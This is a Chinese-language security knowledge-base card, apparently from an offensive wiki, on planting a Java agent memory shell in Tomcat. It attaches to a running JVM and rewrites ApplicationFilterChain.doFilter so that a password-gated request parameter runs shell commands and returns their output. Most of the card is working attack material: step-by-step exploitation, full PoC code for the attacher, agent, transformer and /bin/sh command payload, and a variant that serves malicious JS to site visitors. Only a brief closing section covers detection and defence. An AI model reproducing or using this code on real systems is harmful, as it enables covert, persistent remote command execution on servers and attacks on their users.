---
id: web-java-classloader-agentmain-javassist-filterchain-password-cmd-memshell
title: agentmain + javassist 改写 ApplicationFilterChain.doFilter：口令门控命令内存马与 internalDoFilter 还原
type: scenario
domain: web
path: web/java/classloader
technique: agentmain-javassist-filterchain-password-cmd-memshell
tags:
- java
- java-agent
- agentmain
- instrumentation
- javassist
- retransform
- attach-api
- tomcat
- filter
- memory-shell
- spring-boot
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V915
  verified_at: '2026-11-17T17:34:56+08:00'
  notes: 已对照原文与16张图片核对：agentmain/addTransformer(canRetransform)+retransformClasses、javassist insertBefore doFilter、password门控+exec/cmd参数、任意路由触发、setBody internalDoFilter近似还原、transformer类名不可重复等均与原文一致；口令门控回显截图原文为空链接(img13缺失)，故confidence保持medium。修正：JDK 21+为告警而非默认禁止（已改）。dedup_review成立：与dynamic-servletregistration卡(插入ServletContext动态注册)和deser-attach卡(反序列化驱动Attach)的入口/载荷/危害不同。未验证点：未实机执行注入
url: /docs/web/java/classloader/web-java-classloader-agentmain-javassist-filterchain-password-cmd-memshell/
draft: false
kb_aliases:
- Java Agent 内存马
- doFilter 内存马
- ApplicationFilterChain 内存马
- 口令门控内存马
- insertBefore doFilter
- 内存马还原
---

## 一句话结论

在目标主机拿到与 Java 进程同 UID 的 Shell 后，用 Attach API 把自写 agent jar 注入运行中的 JVM，在 `agentmain` 中对已加载的 `org.apache.catalina.core.ApplicationFilterChain` 执行 `addTransformer(..., true)` + `retransformClasses`，由 javassist 在 `doFilter` 方法入口 `insertBefore` 一段「口令参数校验 + 命令执行 + 直接写响应并 return」的代码，即可得到一个任意路由可触发、不落盘、重启前持续有效的 Filter 内存马；因为 `doFilter` 原逻辑只是转调 `internalDoFilter`，还可用 `setBody` 近似还原。

## 原理

- **为什么能在运行中改类**：JDK 1.5 起提供 `java.lang.instrument`。Attach API（`com.sun.tools.attach.VirtualMachine.attach(pid)` → `loadAgent(jarPath)`）让外部进程把 agent jar 装进目标 JVM，JVM 调用清单中 `Agent-Class` 指向类的 `agentmain(String, Instrumentation)`，从而在运行期拿到 `Instrumentation` 实例，无需 `-javaagent` 启动参数。
- **redefine/retransform 的区别与选择**：`addTransformer(transformer, canRetransform=true)` 注册可重转换的 `ClassFileTransformer` 后，对已加载类调用 `retransformClasses(Class...)`，JVM 会把「加载时的原始字节码」重新交给 transformer，transformer 返回的字节码通过校验后替换内存中的类定义。`redefineClasses` 是直接给新定义，无法看到原始字节码；做「在方法体上插一段」时 retransform + javassist 更自然。
- **为什么选 `ApplicationFilterChain#doFilter`**：Tomcat/Spring Boot 内嵌 Tomcat 处理每个请求都会经过该 Filter 链入口，方法签名 `doFilter(ServletRequest, ServletResponse)` 的 `$1`/`$2` 就是当前请求与响应对象，与业务路由、Controller 完全无关，因此任意 URL、任意 HTTP 方法都会执行插入代码。
- **insertBefore 而不是 setBody**：`insertBefore` 把代码插到方法体最前面但保留原逻辑；不命中口令时正常放行，命中时执行命令、写回显并 `return`，请求不再进入后续过滤器与业务代码，响应中只有命令输出，降低对正常业务的干扰。
- **口令门控的意义**：插入代码先检查 `password` 参数是否等于攻击者设定的口令，再用第二个参数（如 `exec`/`cmd`）传命令，扫描器或管理员普通访问不会触发命令执行，也避免「任何参数都能打」的显眼特征。
- **为什么可近似还原**：`ApplicationFilterChain.doFilter` 的原始逻辑核心就是设置 SecurityManager 分支后调用 `this.internalDoFilter(request, response)`。用 javassist `setBody` 把方法体替换为 `$0.internalDoFilter($1, $2)` 即可恢复请求处理能力（会丢掉原方法中 `Globals.IS_SECURITY_ENABLED` 的特权分支，属于近似还原）；真正精确的还原是 `removeTransformer` 后再次 `retransformClasses`（JVM 以加载时原始字节码为基准）或直接重启。
- **限制**：同一个 Agent 容器内按类名区分的 transformer 只能注册一次，重复注入需换 transformer 类名；已注入的类改写无法在运行中完全清理干净；JDK 21+ 对动态加载 agent 发出告警（`-XX:+EnableDynamicAgentLoading` 可抑制告警，后续版本计划默认禁止），目标加 `-XX:+DisableAttachMechanism` 时 Attach 直接失败。

## 触发条件

- 攻击者已在目标主机获得命令执行/Shell，且与目标 JVM 同 UID（或 root/有 ptrace 权限）；跨用户 Attach 会失败。
- 目标 JVM 未设置 `-XX:+DisableAttachMechanism`，`/tmp`（或 `java.io.tmpdir`）对双方可写，能创建 `.attach_pid<PID>` 与 `.java_pid<PID>`。
- 目标为 Servlet 容器（Tomcat / Spring Boot 内嵌 Tomcat），`ApplicationFilterChain` 已加载且 `isModifiableClass` 为真；未部署会拦截 `retransformClasses` 的 RASP/安全管理器。
- agent jar 与 javassist 依赖已打进同一个 jar，且该 jar 在目标机可读路径上。

## 利用步骤

1. 确认目标进程与容器：`ps -ef | grep -E 'catalina|Bootstrap'`、`jps -l`，记录 PID；确认应用为 Tomcat/Spring Boot。
2. 编写 Attacher：读取 PID 与 agent jar 路径，`VirtualMachine.attach(id)` → `loadAgent(jarName)` → `detach()`。
3. 编写 Agent：`agentmain(String, Instrumentation)` 中遍历 `inst.getAllLoadedClasses()`，命中 `org.apache.catalina.core.ApplicationFilterChain` 时注册 `new TransformerDemo()`（canRetransform=true）并 `retransformClasses`。
4. 编写 Transformer：javassist 取 `ApplicationFilterChain` 的 `doFilter` 方法，`insertBefore` 读自 `start.txt` 的载荷代码，`toBytes()` 返回、`detach()` 释放。
5. 打包：`MANIFEST.MF` 声明 `Agent-Class`、`Can-Redefine-Classes: true`、`Can-Retransform-Classes: true`，jar 内含 javassist。
6. 在目标机执行 `java -jar attacher.jar <PID> ./agent.jar` 完成注入；目标日志出现 agent 打印即成功。
7. 访问任意路径带上口令与命令参数验证：`curl 'http://127.0.0.1:8080/?password=<口令>&exec=id'`。
8. 需要收敛时用 `setBody` 还原 `doFilter`（或移除 transformer 后 retransform、或重启）。

## PoC

Attacher：

```java
import com.sun.tools.attach.VirtualMachine;

public class AgentMain {
    public static void main(String[] args) throws Exception {
        VirtualMachine vm = VirtualMachine.attach(args[0]); // 目标 pid
        vm.loadAgent(args[1]);                              // agent jar 绝对路径
        vm.detach();
    }
}
```

Agent 与 Transformer（核心）：

```java
public class AgentDemo {
    public static void agentmain(String args, Instrumentation inst) throws Exception {
        for (Class c : inst.getAllLoadedClasses()) {
            if (c.getName().equals("org.apache.catalina.core.ApplicationFilterChain")) {
                inst.addTransformer(new TransformerDemo(), true);
                inst.retransformClasses(c);
            }
        }
    }
}

public class TransformerDemo implements ClassFileTransformer {
    static final String editClassName = "org.apache.catalina.core.ApplicationFilterChain";
    static final String editMethod = "doFilter";

    public byte[] transform(ClassLoader loader, String className, Class<?> classBeingRedefined,
                            java.security.ProtectionDomain pd, byte[] classfileBuffer) {
        try {
            ClassPool cp = ClassPool.getDefault();
            if (classBeingRedefined != null)
                cp.insertClassPath(new ClassClassPath(classBeingRedefined));
            CtClass cc = cp.get(editClassName);
            CtMethod m = cc.getDeclaredMethod(editMethod);
            m.insertBefore(readSource("start.txt"));
            byte[] bytes = cc.toBytes();
            cc.detach();
            return bytes;
        } catch (Exception e) { e.printStackTrace(); return null; }
    }
}
```

`start.txt`（插入到 doFilter 开头的载荷，口令与参数名可自定义）：

```java
{
    javax.servlet.http.HttpServletRequest req = (javax.servlet.http.HttpServletRequest) $1;
    javax.servlet.http.HttpServletResponse resp = (javax.servlet.http.HttpServletResponse) $2;
    String password = req.getParameter("password");
    if (password != null && password.equals("<口令>")) {
        String cmd = req.getParameter("exec");
        if (cmd != null && cmd.length() > 0) {
            java.io.InputStream in = Runtime.getRuntime().exec(
                new String[]{"/bin/sh", "-c", cmd}).getInputStream();
            byte[] buf = new byte[4096]; int n;
            StringBuilder sb = new StringBuilder();
            while ((n = in.read(buf)) != -1) sb.append(new String(buf, 0, n));
            resp.getWriter().write(sb.toString());
            resp.getWriter().flush();
            return; // 不再进入后续过滤器与业务逻辑
        }
    }
}
```

`MANIFEST.MF`：

```text
Manifest-Version: 1.0
Agent-Class: com.example.AgentDemo
Can-Redefine-Classes: true
Can-Retransform-Classes: true
```

还原（近似）：

```java
CtMethod m = cc.getDeclaredMethod("doFilter");
m.setBody("{ final javax.servlet.ServletRequest req = $1; " +
          "  final javax.servlet.ServletResponse res = $2; " +
          "  $0.internalDoFilter(req,res); }");
```

## 变体与关联

- 变体（路由劫持/前端投毒）：同一 `insertBefore` 位置不执行命令，而是判断 `request.getRequestURI()` 是否等于页面引用的静态资源（如 `/static/js/1.js`），命中就 `response.getWriter().write(<恶意 JS>)` 并 return。访问业务页面时浏览器加载该资源即被替换为攻击者 JS，可在已控站点上打所有访问者；与主场景同 sink，属同一注入能力的不同利用面。
- 变体（Hook 点）：`HttpServlet.service`、`StandardContextValve.invoke`、Spring `DispatcherServlet.doDispatch`、框架 Filter（`DelegatingFilterProxy`、`AbstractShiroFilter`）均可；越靠近请求入口覆盖越广。
- 变体（命令通道）：用请求头代替参数、POST 代替 GET（避免中间件/网关只记录 GET 的访问日志）、`ProcessBuilder` 支持管道与重定向。
- 关联：[[web-java-classloader-deser-attach-agent-filterchain-memshell]]（同一 doFilter sink，但入口是反序列化链驱动 Attach，需要先反射补 tools.jar）；[[web-java-classloader-attach-api-jvmti-agent-memory-shell]]（同一 Attach 入口但改写 `HttpServlet.service`，X-Token 触发）；[[web-java-classloader-agentmain-filterchain-dynamic-servletregistration]]（agentmain + doFilter 但插入的是 Servlet 动态注册代码）；[[web-java-classloader-agent-asm-framework-filter-memshell]]（主机 Shell 入口、ASM 引擎改写框架 Filter 的工程化版本）。
- 关联（同一注入能力改 Shiro 密钥）：[[web-java-framework-shiro-agent-hook-getdecryptioncipherkey-replace-key]]。
- 边界：JDK 9+ 需 `jdk.attach` 模块（`--add-modules jdk.attach` 或在 JDK 8 用 tools.jar）；同一 transformer 类名无法重复注册；`setBody` 还原会破坏 SecurityManager 分支，生产环境建议直接重启；内存马随进程重启消失。

## 检测与防御

- 检测（主机）：`/tmp/.attach_pid*`、`.java_pid*` 的异常创建；`jcmd <pid> Thread.print` 出现 `Attach Listener` 线程；非运维时段的 `loadAgent`/`java -cp tools.jar` 行为；agent jar 文件落地。
- 检测（JVM/字节码）：对 `ApplicationFilterChain.doFilter` 做字节码基线比对（`jcmd GC.class_stats`、Arthas `jad` 反编译）；RASP hook `Instrumentation#addTransformer`/`retransformClasses` 并告警；请求中出现固定口令参数直达根路径的异常访问。
- 防御：`-XX:+DisableAttachMechanism` 禁用 Attach；systemd `PrivateTmp=true` 隔离 tmp；限制 Web 进程账户的 Shell 与文件写权限；部署 RASP 并保护其 transformer；升级 JDK（21+ 动态加载 agent 告警，后续版本计划默认禁止）。
- 处置：重启进程可清除；不重启时需移除恶意 transformer 并对目标类再次 retransform 恢复原始字节码，同时排查入口漏洞（上传/反序列化/弱口令）与横向痕迹。
